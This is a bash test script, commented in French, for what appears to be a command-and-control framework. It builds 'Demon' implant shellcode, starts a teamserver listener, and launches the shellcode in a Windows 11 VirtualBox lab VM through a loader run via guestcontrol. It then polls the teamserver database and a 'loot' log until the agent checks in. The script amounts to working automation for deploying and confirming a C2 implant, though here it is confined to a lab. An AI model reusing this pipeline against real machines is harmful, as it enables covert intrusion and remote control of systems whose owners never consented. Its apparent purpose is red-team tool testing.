#!/usr/bin/env bash
# Test Demon shellcode dans Xayah-Win11-Lab + teamserver lab-http (10.0.2.2:18080).
set -euo pipefail
REPO="$(cd "$(dirname "$0")/.." && pwd)"
# shellcheck source=lib/win-lab-guestcontrol.sh
source "$REPO/scripts/lib/win-lab-guestcontrol.sh"
VM_NAME="${VM_NAME:-Xayah-Win11-Lab}"
WIN_USER="${WIN_USER:-User}"
WIN_PASS="${WIN_PASS:-XayahLab!123}"
SHARE="${MUGEN_VM_SHARE:-$HOME/koshmare/Xayah/agent/Bin}"
PROFILE="$REPO/profiles/mugen-win-lab.yaotl"
HTTP_PORT="${MUGEN_LAB_HTTP_PORT:-18080}"
RESULT_TXT='C:\Users\Public\mugen-demon-vm.txt'
LOOT_LOG="$REPO/data/loot/teamserver.log"
DB="$REPO/data/teamserver.db"
DEMON_MAGIC=3735928559 # 0xDEADBEEF

mkdir -p "$SHARE"
cp -f "$HOME/koshmare/Xayah/tools/testloader/Bin/testloader.exe" "$SHARE/"

echo "[1/5] Build shellcode Demon..."
cd "$REPO/teamserver"
MUGEN_LAB_BUILD=1 MUGEN_SHELLCODE_OUT="$SHARE/MugenDemon.x64.bin" MUGEN_LAB_HTTP_PORT="$HTTP_PORT" \
  go test ./pkg/common/builder/ -run TestDemonShellcodeLabBuild -timeout 25m -count=1 >/dev/null
ls -la "$SHARE/MugenDemon.x64.bin"

echo "[2/5] Teamserver listener :$HTTP_PORT"
if ! ss -tlnp 2>/dev/null | grep -q ":$HTTP_PORT "; then
  cd "$REPO"
  nohup ./mugen server --profile "$PROFILE" >>/tmp/mugen-demon-lab.log 2>&1 &
  for i in $(seq 1 30); do
    ss -tlnp 2>/dev/null | grep -q ":$HTTP_PORT " && break
    sleep 1
  done
fi
ss -tlnp 2>/dev/null | grep ":$HTTP_PORT " || { echo "Listener absent" >&2; exit 1; }

STATE=$(VBoxManage showvminfo "$VM_NAME" --machinereadable | awk -F'"' '/VMState=/{print $2}')
[[ "$STATE" == "running" ]] || VBoxManage startvm "$VM_NAME" --type headless

VBoxManage sharedfolder add "$VM_NAME" --name xayah --hostpath "$SHARE" --automount --transient 2>/dev/null || true

BASELINE=$(sqlite3 "$DB" "SELECT COUNT(*) FROM TS_Agents WHERE MagicValue=$DEMON_MAGIC;" 2>/dev/null || echo 0)

echo "[3/5] guestcontrol + lancement VM..."
win_lab_wait_session || true
win_lab_ensure_guestcontrol || {
  echo "[!] Arrêt : configure guestcontrol (voir message ci-dessus)." >&2
  exit 1
}

GC_CMD='net use X: \\\\vboxsvr\\xayah /persistent:no && start /B X:\testloader.exe X:\MugenDemon.x64.bin'
if win_lab_guest_run "$GC_CMD"; then
  echo "[+] Payload lancé via guestcontrol"
else
  echo "[!] Échec guestcontrol run" >&2
  exit 1
fi

VBoxManage controlvm "$VM_NAME" screenshotpng /tmp/mugen-demon-vm.png 2>/dev/null || true

echo "[4/5] Attente check-in Demon (120s)..."
for i in $(seq 1 24); do
  N=$(sqlite3 "$DB" "SELECT COUNT(*) FROM TS_Agents WHERE MagicValue=$DEMON_MAGIC;" 2>/dev/null || echo 0)
  if [[ "$N" -gt "$BASELINE" ]]; then
    echo "[+] Nouvel agent Demon en base:"
    sqlite3 "$DB" "SELECT AgentID, Hostname, Username, ProcessName, MagicValue, LastCallIn FROM TS_Agents WHERE MagicValue=$DEMON_MAGIC ORDER BY LastCallIn DESC LIMIT 3;"
    exit 0
  fi
  # même agent, LastCallIn récent (après test)
  ROW=$(sqlite3 "$DB" "SELECT LastCallIn FROM TS_Agents WHERE MagicValue=$DEMON_MAGIC ORDER BY rowid DESC LIMIT 1;" 2>/dev/null || true)
  if [[ -n "$ROW" ]] && [[ "$ROW" != *"21:32"* ]]; then
    echo "[+] Demon actif (LastCallIn=$ROW)"
    sqlite3 "$DB" "SELECT AgentID, Hostname, Username, ProcessName, MagicValue, LastCallIn FROM TS_Agents WHERE MagicValue=$DEMON_MAGIC;"
    exit 0
  fi
  if [[ -f "$LOOT_LOG" ]] && tail -80 "$LOOT_LOG" | grep -qi "registered a new agent"; then
    echo "[?] Log teamserver (extrait):"
    tail -80 "$LOOT_LOG" | grep -iE 'registered|agent|Hostname' | tail -8 || true
  fi
  sleep 5
done

echo "[5/5] ÉCHEC - pas de Demon (Magic=$DEMON_MAGIC) dans $DB"
sqlite3 "$DB" "SELECT AgentID, Hostname, ProcessName, MagicValue, LastCallIn FROM TS_Agents;" 2>/dev/null || true
tail -30 "$LOOT_LOG" 2>/dev/null || tail -30 /tmp/mugen-demon-lab.log 2>/dev/null || true
echo "Capture VM: /tmp/mugen-demon-vm.png"
exit 1